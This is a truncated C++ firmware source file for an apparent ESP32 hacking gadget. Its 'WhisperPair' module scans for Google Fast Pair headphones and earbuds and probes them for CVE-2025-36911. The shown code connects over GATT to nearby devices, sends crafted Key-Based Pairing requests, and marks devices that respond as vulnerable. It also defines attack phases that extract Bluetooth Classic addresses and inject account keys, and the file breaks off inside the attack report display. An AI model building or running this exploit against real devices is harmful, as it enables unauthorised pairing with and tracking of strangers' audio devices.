// ===========================================================================
// HailCat WhisperPair - split out of bluetooth_attacks.cpp (Stage 3, Part C).
// Body is verbatim, including the namespace wrapper.
#include "bluetooth_attacks.h"
#include "ble/ble_common.h"
#include "shared.h"
#include "touch_buttons.h"
#include "utils.h"
#include "icon.h"
#include "nrf24_config.h"
#include "spi_manager.h"
#include "wp_loot_viewer.h"
#include <BLEDevice.h>
#include <BLEAdvertising.h>
#include <SPI.h>
#include <WiFi.h>
#include <SD.h>
#include "esp_gap_ble_api.h"
#include "esp_bt_main.h"
#include "esp_bt.h"
#include "esp_wifi.h"

// ===========================================================================

// ═══════════════════════════════════════════════════════════════════════════
// WHISPERPAIR - CVE-2025-36911 Fast Pair Vulnerability Scanner
// Scans for Google Fast Pair devices and probes for WhisperPair vulnerability
// Phase 1: Discovery + GATT Service Probe
// ═══════════════════════════════════════════════════════════════════════════

namespace WhisperPair {

// ─── Constants ───────────────────────────────────────────────────────────
#define WP_MAX_DEVICES 16
#define WP_LINE_HEIGHT 16
#define WP_MAX_VISIBLE 12
#define WP_SCAN_SECS 8

// ─── Probe Result Codes ──────────────────────────────────────────────────
#define WPR_NONE        0   // Not probed yet
#define WPR_UNREACHABLE 1   // GATT connection failed
#define WPR_NO_SERVICE  2   // Fast Pair service not found
#define WPR_NO_CHAR     3   // KBP characteristic not found (patched)
#define WPR_EXPOSED     4   // KBP char found outside pairing mode
#define WPR_VULNERABLE  5   // Device responded to KBP request

// ─── Known Fast Pair Model IDs ───────────────────────────────────────────
// Same model IDs as BleSpoofer FAST_PAIR_MODELS array (verified working)
struct WPModel {
    uint8_t id[3];
    const char* name;
};

static const WPModel wpModels[] = {
    {{0xD9, 0x93, 0x30}, "Pixel Buds Pro"},
    {{0x82, 0x1F, 0x66}, "Pixel Buds A"},
    {{0x71, 0x7F, 0x41}, "Pixel Buds"},
    {{0xF5, 0x24, 0x94}, "Sony WH-XM4"},
    {{0xF0, 0x09, 0x17}, "Sony WH-XM5"},
    {{0x01, 0x00, 0x06}, "Bose NC 700"},
    {{0xEF, 0x44, 0x63}, "Bose QC Ultra"},
    {{0x03, 0x1E, 0x06}, "JBL Flip 6"},
    {{0x92, 0xB2, 0x5E}, "JBL LivePro2"},
    {{0x1E, 0x89, 0xA7}, "Razer HH"},
    {{0x02, 0xAA, 0x91}, "Jabra 75t"},
    {{0x2D, 0x7A, 0x23}, "Nothing Ear1"},
    {{0xD4, 0x46, 0xA7}, "Sony LinkBuds"},
    {{0x72, 0xEF, 0x62}, "Gal Buds FE"},
    {{0xF5, 0x8D, 0x14}, "JBL Buds Pro"},
};
#define WP_MODEL_COUNT (sizeof(wpModels) / sizeof(wpModels[0]))

// ─── Device Info ─────────────────────────────────────────────────────────
struct FPDevice {
    char addrStr[18];               // "AA:BB:CC:DD:EE:FF"
    esp_ble_addr_type_t addrType;
    uint32_t modelId;
    int rssi;
    char name[24];
    uint8_t result;                 // WPR_* code
};

// ─── State ───────────────────────────────────────────────────────────────
static bool wpInit = false;
static bool wpExit = false;
static bool inResult = false;
static FPDevice wpDevs[WP_MAX_DEVICES];
static int wpCount = 0;
static int wpCurIdx = 0;
static int wpListStart = 0;
static int wpProbeIdx = -1;
static BLEScan* pWpScan = nullptr;
static BLEClient* pWpClient = nullptr;
static volatile bool wpNotifRx = false;
static uint8_t wpNotifData[20];
static size_t wpNotifLen = 0;

// GATT UUIDs
static BLEUUID wpFpUUID16((uint16_t)0xFE2C);
static BLEUUID wpFpUUID128("0000fe2c-0000-1000-8000-00805f9b34fb");
static BLEUUID wpKbpUUID("fe2c1234-8366-4814-8eb0-01de32100bea");

// Icon bar
static int wpIconX[2] = {210, 10};
static int wpIconY = 20;

// Attack-phase UUIDs created as locals in wpRunAttack() to save DRAM

// ─── KBP Exploit Strategies ─────────────────────────────────────────────
struct WPStrategy {
    const char* name;
    uint8_t flags;
};

static const WPStrategy wpStrategies[] = {
    {"RAW_KBP",      0x11},
    {"WITH_SEEKER",  0x02},
    {"RETROACTIVE",  0x0A},
    {"EXTENDED",     0x10},
};

// ─── Attack Result ──────────────────────────────────────────────────────
struct WPAttackResult {
    bool phase1Done;
    bool phase2Done;
    bool phase3Done;
    int  strategyUsed;          // which strategy got first response (-1 = none)
    uint8_t brEdrAddr[6];       // extracted BR/EDR (Classic BT) address
    bool hasBrEdr;
    uint8_t kbpResp[20];        // raw KBP notification response
    size_t  kbpRespLen;
    bool acctKeyWritten;        // Phase 2 success
    uint8_t acctKey[16];        // the account key we injected
    bool hasPasskey;            // Phase 3 — passkey char exists
    bool hasAdditional;         // Phase 3 — additional data char exists
    uint8_t modelIdBytes[3];    // from GATT char read
    bool hasModelId;
    char firmware[20];          // firmware revision string
    bool hasFirmware;
    uint8_t strategyResults[4]; // 0=not tried, 1=fail, 2=success
};

// ─── Attack State ───────────────────────────────────────────────────────
static bool inAttack = false;
static bool inAttackResult = false;
static bool inLootViewer = false;
static int  atkResultPage = 0;
static WPAttackResult wpAtkResult;

// ─── Attack Scrolling Log ───────────────────────────────────────────────
#define WP_ATK_LOG_LINES 10
#define WP_ATK_LOG_WIDTH 36
static char wpAtkLog[WP_ATK_LOG_LINES][WP_ATK_LOG_WIDTH];
static uint16_t wpAtkLogColors[WP_ATK_LOG_LINES];
static int wpAtkLogCount = 0;

// ─── Helpers ─────────────────────────────────────────────────────────────
static const char* wpLookupModel(uint32_t mid) {
    for (int i = 0; i < (int)WP_MODEL_COUNT; i++) {
        uint32_t m = ((uint32_t)wpModels[i].id[0] << 16) |
                     ((uint32_t)wpModels[i].id[1] << 8) |
                     wpModels[i].id[2];
        if (m == mid) return wpModels[i].name;
    }
    return nullptr;
}

static const char* wpResultStr(uint8_t r) {
    switch (r) {
        case WPR_UNREACHABLE: return "UNREACHABLE";
        case WPR_NO_SERVICE:  return "NO FP SERVICE";
        case WPR_NO_CHAR:     return "SECURE";
        case WPR_EXPOSED:     return "EXPOSED";
        case WPR_VULNERABLE:  return "VULNERABLE";
        default:              return "NOT TESTED";
    }
}

static uint16_t wpResultColor(uint8_t r) {
    switch (r) {
        case WPR_NO_CHAR:     return HALEHOUND_GREEN_OK;   // Green
        case WPR_EXPOSED:     return HALEHOUND_YELLOW;   // Yellow
        case WPR_VULNERABLE:  return HALEHOUND_RED;   // Red
        default:              return HALEHOUND_GUNMETAL;
    }
}

// ─── Notification Callback ───────────────────────────────────────────────
static void wpNotifyCb(BLERemoteCharacteristic* pChar, uint8_t* data, size_t len, bool isNotify) {
    wpNotifRx = true;
    wpNotifLen = (len > 20) ? 20 : len;
    memcpy(wpNotifData, data, wpNotifLen);
    #if CYD_DEBUG
    Serial.printf("[WP] KBP notification received! len=%d\n", len);
    for (size_t i = 0; i < wpNotifLen; i++) Serial.printf("%02X ", wpNotifData[i]);
    Serial.println();
    #endif
}

// ─── UI Drawing ──────────────────────────────────────────────────────────
static void wpDrawHeader() {
    tft.drawLine(0, 19, tft.width(), 19, HALEHOUND_MAGENTA);
    tft.fillRect(0, 20, SCREEN_WIDTH, 16, HALEHOUND_DARK);
    tft.drawBitmap(wpIconX[0], wpIconY, bitmap_icon_undo, 16, 16, HALEHOUND_MAGENTA);
    tft.drawBitmap(wpIconX[1], wpIconY, bitmap_icon_go_back, 16, 16, HALEHOUND_MAGENTA);
    tft.drawBitmap(112, wpIconY, bitmap_icon_sdcard, 16, 16, HALEHOUND_MAGENTA);
    tft.drawLine(0, 36, SCREEN_WIDTH, 36, HALEHOUND_HOTPINK);
    // StellaMystica glitch title — chromatic aberration effect
    drawGlitchTitle(55, "WHISPERPAIR");
    // CVE subtitle centered in electric blue
    tft.setTextSize(1);
    tft.setTextColor(HALEHOUND_MAGENTA);
    int cveW = 14 * 6;
    tft.setCursor((SCREEN_WIDTH - cveW) / 2, 68);
    tft.print("CVE-2025-36911");
}

static void wpDrawList() {
    tft.fillRect(0, 78, SCREEN_WIDTH, SCREEN_HEIGHT - 78, HALEHOUND_BLACK);

    // Sub-header bar — dark background like spoofer mode bar
    tft.fillRect(0, 78, SCREEN_WIDTH, 16, HALEHOUND_DARK);
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(5, 82);
    tft.print("Fast Pair Targets: ");
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.print(wpCount);
    tft.drawLine(0, 94, SCREEN_WIDTH, 94, HALEHOUND_HOTPINK);

    if (wpCount == 0) {
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(10, 105);
        tft.print("No Fast Pair devices");
        tft.setCursor(10, 120);
        tft.print("found nearby.");
        tft.setTextColor(HALEHOUND_VIOLET);
        tft.setCursor(10, 145);
        tft.print("Ensure targets are powered");
        tft.setCursor(10, 158);
        tft.print("on and within BLE range.");
        tft.setTextColor(HALEHOUND_HOTPINK);
        tft.setCursor(5, SCREEN_HEIGHT - 12);
        tft.print("SEL=Rescan  BACK=Exit");
        return;
    }

    int y = 98;
    for (int i = 0; i < WP_MAX_VISIBLE && i + wpListStart < wpCount; i++) {
        int idx = i + wpListStart;
        FPDevice& d = wpDevs[idx];

        if (idx == wpCurIdx) {
            tft.fillRect(0, y - 2, SCREEN_WIDTH, WP_LINE_HEIGHT, HALEHOUND_DARK);
            tft.setTextColor(HALEHOUND_HOTPINK);
            tft.setCursor(5, y);
            tft.print("> ");
        } else {
            tft.setTextColor(HALEHOUND_MAGENTA);
            tft.setCursor(5, y);
            tft.print("  ");
        }

        tft.setCursor(20, y);
        String nm = String(d.name).substring(0, 14);
        tft.print(nm);

        if (d.result != WPR_NONE) {
            tft.setCursor(SCREEN_WIDTH - 65, y);
            tft.setTextColor(wpResultColor(d.result));
            if (d.result == WPR_VULNERABLE) tft.print("VULN");
            else if (d.result == WPR_EXPOSED) tft.print("EXPD");
            else if (d.result == WPR_NO_CHAR) tft.print("OK");
            else tft.print("--");
        } else {
            tft.setCursor(SCREEN_WIDTH - 50, y);
            tft.setTextColor(HALEHOUND_VIOLET);
            tft.print(d.rssi);
            tft.print("dB");
        }

        y += WP_LINE_HEIGHT;
    }

    tft.drawLine(0, SCREEN_HEIGHT - 18, SCREEN_WIDTH, SCREEN_HEIGHT - 18, HALEHOUND_DARK);
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setCursor(5, SCREEN_HEIGHT - 12);
    tft.print("SEL=Probe UP/DN=Nav L=Scan");
}

static void wpDrawProbeStatus(int line, const char* msg, uint16_t col) {
    int y = 135 + line * 15;
    tft.fillRect(0, y, SCREEN_WIDTH, 14, HALEHOUND_BLACK);
    tft.setTextColor(col);
    tft.setCursor(10, y);
    tft.print(msg);
}

static void wpDrawResult() {
    tft.fillRect(0, 78, SCREEN_WIDTH, SCREEN_HEIGHT - 78, HALEHOUND_BLACK);

    FPDevice& d = wpDevs[wpProbeIdx];

    // Sub-header bar
    tft.fillRect(0, 78, SCREEN_WIDTH, 16, HALEHOUND_DARK);
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(5, 82);
    tft.print("PROBE RESULT");
    tft.drawLine(0, 94, SCREEN_WIDTH, 94, HALEHOUND_HOTPINK);

    int y = 100;
    // Labels in electric blue, values in hot pink
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(10, y); tft.print("Name: ");
    tft.setTextColor(HALEHOUND_HOTPINK); tft.print(d.name);
    y += 15;
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(10, y); tft.print("MAC:  ");
    tft.setTextColor(HALEHOUND_HOTPINK); tft.print(d.addrStr);
    y += 15;
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(10, y); tft.print("RSSI: ");
    tft.setTextColor(HALEHOUND_HOTPINK); tft.print(d.rssi); tft.print(" dBm");
    y += 15;
    tft.setTextColor(HALEHOUND_MAGENTA);
    char modelHex[16];
    snprintf(modelHex, sizeof(modelHex), "0x%06X", d.modelId);
    tft.setCursor(10, y); tft.print("Model: ");
    tft.setTextColor(HALEHOUND_HOTPINK); tft.print(modelHex);
    y += 20;

    // Result banner with rounded border
    tft.drawLine(0, y - 4, SCREEN_WIDTH, y - 4, HALEHOUND_DARK);
    uint16_t rc = wpResultColor(d.result);
    tft.fillRoundRect(8, y, SCREEN_WIDTH - 16, 26, 4, rc);
    tft.drawRoundRect(7, y - 1, SCREEN_WIDTH - 14, 28, 4, HALEHOUND_MAGENTA);
    tft.setTextColor(HALEHOUND_BLACK);
    const char* rs = wpResultStr(d.result);
    int tw = strlen(rs) * 6;
    tft.setCursor((SCREEN_WIDTH - tw) / 2, y + 8);
    tft.print(rs);
    y += 36;

    // Explanation text
    tft.setTextColor(HALEHOUND_MAGENTA);
    switch (d.result) {
        case WPR_VULNERABLE:
            tft.setCursor(10, y);
            tft.print("Device responded to KBP");
            tft.setCursor(10, y + 14);
            tft.print("request outside pair mode");
            tft.setCursor(10, y + 30);
            tft.setTextColor(HALEHOUND_RED);
            tft.print("CVE-2025-36911 CONFIRMED");
            break;
        case WPR_EXPOSED:
            tft.setCursor(10, y);
            tft.print("KBP characteristic found");
            tft.setCursor(10, y + 14);
            tft.print("outside pairing mode.");
            tft.setCursor(10, y + 30);
            tft.setTextColor(HALEHOUND_YELLOW);
            tft.print("Potentially vulnerable");
            break;
        case WPR_NO_CHAR:
            tft.setCursor(10, y);
            tft.print("FP service present but");
            tft.setCursor(10, y + 14);
            tft.print("KBP char not exposed.");
            tft.setCursor(10, y + 30);
            tft.setTextColor(HALEHOUND_GREEN_OK);
            tft.print("Appears patched");
            break;
        case WPR_NO_SERVICE:
            tft.setCursor(10, y);
            tft.print("Fast Pair GATT service");
            tft.setCursor(10, y + 14);
            tft.print("not accessible via GATT");
            break;
        case WPR_UNREACHABLE:
            tft.setCursor(10, y);
            tft.print("GATT connection failed.");
            tft.setCursor(10, y + 14);
            tft.print("Target may be out of range");
            break;
    }

    // Bottom bar with ATTACK button for vulnerable devices
    tft.drawLine(0, SCREEN_HEIGHT - 38, SCREEN_WIDTH, SCREEN_HEIGHT - 38, HALEHOUND_DARK);
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setCursor(5, SCREEN_HEIGHT - 12);
    tft.print("BACK");

    if (d.result == WPR_EXPOSED || d.result == WPR_VULNERABLE) {
        tft.fillRoundRect(140, SCREEN_HEIGHT - 34, 92, 26, 4, HALEHOUND_RED);
        tft.drawRoundRect(139, SCREEN_HEIGHT - 35, 94, 28, 4, HALEHOUND_MAGENTA);
        tft.drawBitmap(146, SCREEN_HEIGHT - 29, bitmap_icon_sword, 16, 16, HALEHOUND_BLACK);
        tft.setTextColor(HALEHOUND_BLACK);
        tft.setCursor(166, SCREEN_HEIGHT - 25);
        tft.print("ATTACK");
    }
}

// ─── Scan ────────────────────────────────────────────────────────────────
static void wpDoScan() {
    wpCount = 0;
    wpCurIdx = 0;
    wpListStart = 0;

    tft.fillRect(0, 78, SCREEN_WIDTH, SCREEN_HEIGHT - 78, HALEHOUND_BLACK);
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(10, 88);
    tft.print("[*] FAST PAIR SCAN ACTIVE");
    tft.drawLine(10, 98, 200, 98, HALEHOUND_DARK);
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setCursor(10, 108);
    tft.print("Hunting targets...");
    tft.setTextColor(HALEHOUND_VIOLET);
    tft.setCursor(10, 128);
    tft.print("Scan duration: ");
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.print(WP_SCAN_SECS);
    tft.print("s");

    BLEScanResults results = pWpScan->start(WP_SCAN_SECS, false);

    int total = results.getCount();
    #if CYD_DEBUG
    Serial.printf("[WP] Scan got %d total BLE devices\n", total);
    #endif

    for (int i = 0; i < total && wpCount < WP_MAX_DEVICES; i++) {
        BLEAdvertisedDevice device = results.getDevice(i);
        if (!device.haveServiceData()) continue;

        BLEUUID sdUUID = device.getServiceDataUUID();
        if (!sdUUID.equals(BLEUUID((uint16_t)0xFE2C))) continue;

        std::string sd = device.getServiceData();
        if (sd.length() < 3) continue;

        // Check duplicate MAC
        String addr = String(device.getAddress().toString().c_str());
        bool dup = false;
        for (int j = 0; j < wpCount; j++) {
            if (addr.equals(wpDevs[j].addrStr)) { dup = true; break; }
        }
        if (dup) continue;

        FPDevice& d = wpDevs[wpCount];
        strncpy(d.addrStr, addr.c_str(), 17);
        d.addrStr[17] = '\0';
        d.addrType = device.getAddressType();
        d.rssi = device.getRSSI();
        d.result = WPR_NONE;

        // Extract model ID (3 bytes big-endian)
        d.modelId = ((uint32_t)(uint8_t)sd[0] << 16) |
                    ((uint32_t)(uint8_t)sd[1] << 8)  |
                    (uint8_t)sd[2];

        const char* known = wpLookupModel(d.modelId);
        if (known) {
            strncpy(d.name, known, 23);
        } else if (device.getName().length() > 0) {
            strncpy(d.name, device.getName().c_str(), 23);
        } else {
            snprintf(d.name, 24, "FP:%06X", d.modelId);
        }
        d.name[23] = '\0';

        wpCount++;

        #if CYD_DEBUG
        Serial.printf("[WP] FP device: %s [%s] RSSI:%d Model:0x%06X\n",
                      d.name, d.addrStr, d.rssi, d.modelId);
        #endif
    }

    wpDrawList();
}

// ─── GATT Probe ──────────────────────────────────────────────────────────
static void wpProbeDevice(int idx) {
    wpProbeIdx = idx;
    inResult = false;
    FPDevice& d = wpDevs[idx];
    wpNotifRx = false;
    d.result = WPR_UNREACHABLE;

    // Stop scan before GATT client operations
    if (pWpScan) pWpScan->stop();

    // Draw probe UI
    tft.fillRect(0, 78, SCREEN_WIDTH, SCREEN_HEIGHT - 78, HALEHOUND_BLACK);
    tft.setTextColor(HALEHOUND_MAGENTA);
    tft.setCursor(5, 82);
    tft.print("[*] PROBING TARGET");
    tft.drawLine(5, 94, 180, 94, HALEHOUND_DARK);
    tft.setTextColor(HALEHOUND_HOTPINK);
    tft.setCursor(10, 100);
    tft.print(d.name);
    tft.setTextColor(HALEHOUND_VIOLET);
    tft.setCursor(10, 115);
    tft.print(d.addrStr);

    // Disconnect from previous target if still connected (user picked a different device)
    if (pWpClient && pWpClient->isConnected()) {
        pWpClient->disconnect();
        delay(300);
    }

    // Create or reuse GATT client
    if (!pWpClient) {
        pWpClient = BLEDevice::createClient();
        if (!pWpClient) {
            #if CYD_DEBUG
            Serial.println("[WP] Failed to create BLE client");
            #endif
            inResult = true;
            wpDrawResult();
            return;
        }
    }

    // Attempt GATT connection
    wpDrawProbeStatus(0, "Connecting...", HALEHOUND_HOTPINK);
    BLEAddress addr(d.addrStr);
    bool connected = pWpClient->connect(addr, d.addrType);

    if (!connected) {
        #if CYD_DEBUG
        Serial.printf("[WP] GATT connect failed: %s\n", d.addrStr);
        #endif
        inResult = true;
        wpDrawResult();
        return;
    }

    wpDrawProbeStatus(0, "Connected!", HALEHOUND_MAGENTA);
    #if CYD_DEBUG
    Serial.printf("[WP] Connected to %s\n", d.addrStr);
    #endif

    // Discover Fast Pair service (try 128-bit then 16-bit UUID)
    wpDrawProbeStatus(1, "Finding FP service...", HALEHOUND_HOTPINK);
    BLERemoteService* pSvc = pWpClient->getService(wpFpUUID128);
    if (!pSvc) {
        pSvc = pWpClient->getService(wpFpUUID16);
    }

    if (!pSvc) {
        d.result = WPR_NO_SERVICE;
        pWpClient->disconnect();
        #if CYD_DEBUG
        Serial.println("[WP] Fast Pair service not found");
        #endif
        inResult = true;
        wpDrawResult();
        return;
    }

    wpDrawProbeStatus(1, "FP Service FOUND!", HALEHOUND_MAGENTA);
    delay(200);

    // Find Key-Based Pairing characteristic
    wpDrawProbeStatus(2, "Finding KBP char...", HALEHOUND_HOTPINK);
    BLERemoteCharacteristic* pKbp = pSvc->getCharacteristic(wpKbpUUID);

    if (!pKbp) {
        d.result = WPR_NO_CHAR;
        pWpClient->disconnect();
        #if CYD_DEBUG
        Serial.println("[WP] KBP char not found — device appears patched");
        #endif
        inResult = true;
        wpDrawResult();
        return;
    }

    // KBP characteristic accessible outside pairing mode!
    wpDrawProbeStatus(2, "KBP Char FOUND!", HALEHOUND_HOTPINK);
    d.result = WPR_EXPOSED;

    #if CYD_DEBUG
    Serial.println("[WP] KBP characteristic accessible outside pairing mode!");
    #endif

    // Subscribe to notifications
    if (pKbp->canNotify()) {
        pKbp->registerForNotify(wpNotifyCb);
        delay(100);
    }

    // Write test KBP request (16 bytes)
    // Byte 0: Message type (0x00 = Key-Based Pairing Request)
    // Byte 1: Flags (0x40 = request provider BR/EDR address)
    // Bytes 4-9: Target BLE address from advertisement
    // Bytes 10-15: Random salt
    wpDrawProbeStatus(3, "Sending KBP request...", HALEHOUND_HOTPINK);

    uint8_t kbpReq[16];
    kbpReq[0] = 0x00;  // KBP Request message type
    kbpReq[1] = 0x40;  // Flags
    kbpReq[2] = 0x00;
    kbpReq[3] = 0x00;
    for (int i = 4; i < 16; i++) kbpReq[i] = (uint8_t)random(256);

    // Parse target address into request bytes 4-9
    uint8_t addrBytes[6];
    sscanf(d.addrStr, "%hhx:%hhx:%hhx:%hhx:%hhx:%hhx",
           &addrBytes[0], &addrBytes[1], &addrBytes[2],
           &addrBytes[3], &addrBytes[4], &addrBytes[5]);
    memcpy(&kbpReq[4], addrBytes, 6);

    // Write the request (try write-with-response first)
    if (pKbp->canWrite()) {
        pKbp->writeValue(kbpReq, 16, true);
    } else {
        pKbp->writeValue(kbpReq, 16, false);
    }

    // Wait up to 3 seconds for notification response
    wpDrawProbeStatus(3, "Waiting for response...", HALEHOUND_HOTPINK);
    unsigned long t0 = millis();
    while (millis() - t0 < 3000 && !wpNotifRx) {
        delay(50);
    }

    if (wpNotifRx) {
        d.result = WPR_VULNERABLE;
        wpDrawProbeStatus(3, "RESPONSE RECEIVED!", HALEHOUND_RED);
        delay(500);
        #if CYD_DEBUG
        Serial.println("[WP] VULNERABLE — responded to KBP outside pairing mode!");
        #endif
    }

    // Stay connected — attack reuses this GATT session to avoid reconnection failures
    // Connection will be cleaned up by wpRunAttack(), cleanup(), or next probe

    inResult = true;
    wpDrawResult();
}

// ─── Attack Log ──────────────────────────────────────────────────────────
static void wpAtkAddLog(const char* msg, uint16_t color) {
    if (wpAtkLogCount < WP_ATK_LOG_LINES) {
        strncpy(wpAtkLog[wpAtkLogCount], msg, WP_ATK_LOG_WIDTH - 1);
        wpAtkLog[wpAtkLogCount][WP_ATK_LOG_WIDTH - 1] = '\0';
        wpAtkLogColors[wpAtkLogCount] = color;
        wpAtkLogCount++;
    } else {
        for (int i = 0; i < WP_ATK_LOG_LINES - 1; i++) {
            memcpy(wpAtkLog[i], wpAtkLog[i + 1], WP_ATK_LOG_WIDTH);
            wpAtkLogColors[i] = wpAtkLogColors[i + 1];
        }
        strncpy(wpAtkLog[WP_ATK_LOG_LINES - 1], msg, WP_ATK_LOG_WIDTH - 1);
        wpAtkLog[WP_ATK_LOG_LINES - 1][WP_ATK_LOG_WIDTH - 1] = '\0';
        wpAtkLogColors[WP_ATK_LOG_LINES - 1] = color;
    }
}

static void wpDrawAtkLog() {
    int startY = 98;
    int lineH = 15;
    int drawCount = (wpAtkLogCount < WP_ATK_LOG_LINES) ? wpAtkLogCount : WP_ATK_LOG_LINES;
    tft.fillRect(0, startY, SCREEN_WIDTH, WP_ATK_LOG_LINES * lineH, HALEHOUND_BLACK);
    for (int i = 0; i < drawCount; i++) {
        tft.setTextColor(wpAtkLogColors[i]);
        tft.setCursor(5, startY + i * lineH);
        tft.print(wpAtkLog[i]);
    }
}

// ─── Attack Report Display ──────────────────────────────────────────────
static void wpDrawAttackReport() {
    if (wpProbeIdx < 0) return;
    FPDevice& d = wpDevs[wpProbeIdx];

    tft.fillRect(0, 78, SCREEN_WIDTH, SCREEN_HEIGHT - 78, HALEHOUND_BLACK);

    if (atkResultPage == 0) {
        // ─── Page 1: Summary ─────────────────────────────────────────
        tft.fillRect(0, 78, SCREEN_WIDTH, 16, HALEHOUND_DARK);
        tft.setTextColor(HALEHOUND_RED);
        tft.setCursor(5, 82);
        tft.print("ATTACK REPORT");
        tft.setTextColor(HALEHOUND_GUNMETAL);
        tft.setCursor(SCREEN_WIDTH - 24, 82);
        tft.print("1/2");
        tft.drawLine(0, 94, SCREEN_WIDTH, 94, HALEHOUND_RED);

        int y = 100;
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(5, y); tft.print("Target: ");
        tft.setTextColor(HALEHOUND_HOTPINK); tft.print(d.name);
        y += 12;
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(5, y); tft.print("BLE: ");
        tft.setTextColor(HALEHOUND_HOTPINK); tft.print(d.addrStr);
        y += 16;

        // BR/EDR address — prominent
        if (wpAtkResult.hasBrEdr) {
            tft.fillRoundRect(5, y, SCREEN_WIDTH - 10, 28, 3, HALEHOUND_DARK);
            tft.drawRoundRect(4, y - 1, SCREEN_WIDTH - 8, 30, 3, HALEHOUND_RED);
            tft.setTextColor(HALEHOUND_RED);
            tft.setCursor(10, y + 3);
            tft.print("BR/EDR:");
            char brStr[20];
            snprintf(brStr, sizeof(brStr), "%02X:%02X:%02X:%02X:%02X:%02X",
                     wpAtkResult.brEdrAddr[0], wpAtkResult.brEdrAddr[1],
                     wpAtkResult.brEdrAddr[2], wpAtkResult.brEdrAddr[3],
                     wpAtkResult.brEdrAddr[4], wpAtkResult.brEdrAddr[5]);
            tft.setCursor(10, y + 15);
            tft.setTextColor(HALEHOUND_HOTPINK);
            tft.print(brStr);
            y += 34;
        } else {
            tft.setTextColor(HALEHOUND_GUNMETAL);
            tft.setCursor(5, y);
            tft.print("BR/EDR: Not extracted");
            y += 14;
        }

        y += 2;
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(5, y);
        tft.print("Phase 1: KBP Exploit");
        y += 12;

        for (int s = 0; s < 4; s++) {
            tft.setCursor(10, y);
            tft.setTextColor(HALEHOUND_VIOLET);
            tft.print(wpStrategies[s].name);
            tft.setCursor(130, y);
            if (wpAtkResult.strategyResults[s] == 2) {
                tft.setTextColor(HALEHOUND_GREEN_OK);
                tft.print("HIT");
            } else if (wpAtkResult.strategyResults[s] == 1) {
                tft.setTextColor(HALEHOUND_GUNMETAL);
                tft.print("---");
            } else {
                tft.setTextColor(HALEHOUND_GUNMETAL);
                tft.print("N/A");
            }
            y += 11;
        }

        y += 4;
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(5, y);
        tft.print("Phase 2: ");
        if (wpAtkResult.acctKeyWritten) {
            tft.setTextColor(HALEHOUND_GREEN_OK);
            tft.print("Key INJECTED");
        } else {
            tft.setTextColor(HALEHOUND_GUNMETAL);
            tft.print("Key not written");
        }
        y += 14;

        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(5, y);
        tft.print("Phase 3: ");
        int intelCount = 0;
        if (wpAtkResult.hasPasskey) intelCount++;
        if (wpAtkResult.hasAdditional) intelCount++;
        if (wpAtkResult.hasModelId) intelCount++;
        if (wpAtkResult.hasFirmware) intelCount++;
        char intelStr[16];
        snprintf(intelStr, sizeof(intelStr), "%d chars found", intelCount);
        tft.setTextColor(intelCount > 0 ? HALEHOUND_GREEN_OK : HALEHOUND_GUNMETAL);
        tft.print(intelStr);

    } else {
        // ─── Page 2: Raw Data ────────────────────────────────────────
        tft.fillRect(0, 78, SCREEN_WIDTH, 16, HALEHOUND_DARK);
        tft.setTextColor(HALEHOUND_RED);
        tft.setCursor(5, 82);
        tft.print("RAW INTEL");
        tft.setTextColor(HALEHOUND_GUNMETAL);
        tft.setCursor(SCREEN_WIDTH - 24, 82);
        tft.print("2/2");
        tft.drawLine(0, 94, SCREEN_WIDTH, 94, HALEHOUND_RED);

        int y = 100;
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(5, y);
        tft.print("KBP Response:");
        y += 12;

        if (wpAtkResult.kbpRespLen > 0) {
            char hexLine[42];
            for (int row = 0; row < 2; row++) {
                int pos = 0;
                for (int i = row * 8; i < (row + 1) * 8 && (size_t)i < wpAtkResult.kbpRespLen; i++) {
                    pos += snprintf(hexLine + pos, sizeof(hexLine) - pos,
                                    "%02X ", wpAtkResult.kbpResp[i]);
                }
                if (pos > 0) {
                    hexLine[pos] = '\0';
                    tft.setTextColor(HALEHOUND_HOTPINK);
                    tft.setCursor(10, y);
                    tft.print(hexLine);
                    y += 11;
                }
            }
        } else {
            tft.setTextColor(HALEHOUND_GUNMETAL);
            tft.setCursor(10, y);
            tft.print("No response captured");
            y += 11;
        }

        y += 6;
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(5, y);
        tft.print("Account Key:");
        y += 12;

        if (wpAtkResult.acctKeyWritten) {
            tft.drawBitmap(SCREEN_WIDTH - 22, y - 10, bitmap_icon_key, 16, 16, HALEHOUND_GREEN_OK);
            char hexLine[42];
            for (int row = 0; row < 2; row++) {
                int pos = 0;
                for (int i = row * 8; i < (row + 1) * 8; i++) {
                    pos += snprintf(hexLine + pos, sizeof(hexLine) - pos,
                                    "%02X ", wpAtkResult.acctKey[i]);
                }
                hexLine[pos] = '\0';
                tft.setTextColor(HALEHOUND_HOTPINK);
                tft.setCursor(10, y);
                tft.print(hexLine);
                y += 11;
            }
        } else {
            tft.setTextColor(HALEHOUND_GUNMETAL);
            tft.setCursor(10, y);
            tft.print("Not written");
            y += 11;
        }

        y += 6;
        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(5, y);
        tft.print("Firmware: ");
        if (wpAtkResult.hasFirmware) {
            tft.setTextColor(HALEHOUND_HOTPINK);
            tft.print(wpAtkResult.firmware);
        } else {
            tft.setTextColor(HALEHOUND_GUNMETAL);
            tft.print("Unknown");
        }
        y += 14;

        tft.setTextColor(HALEHOUND_MAGENTA);
        tft.setCursor(5, y);
        tft.print("Model ID: ");
        if (wpAtkResult.hasModelId) {
            tft.setTextColor(HALEHOUND_HOTPINK);
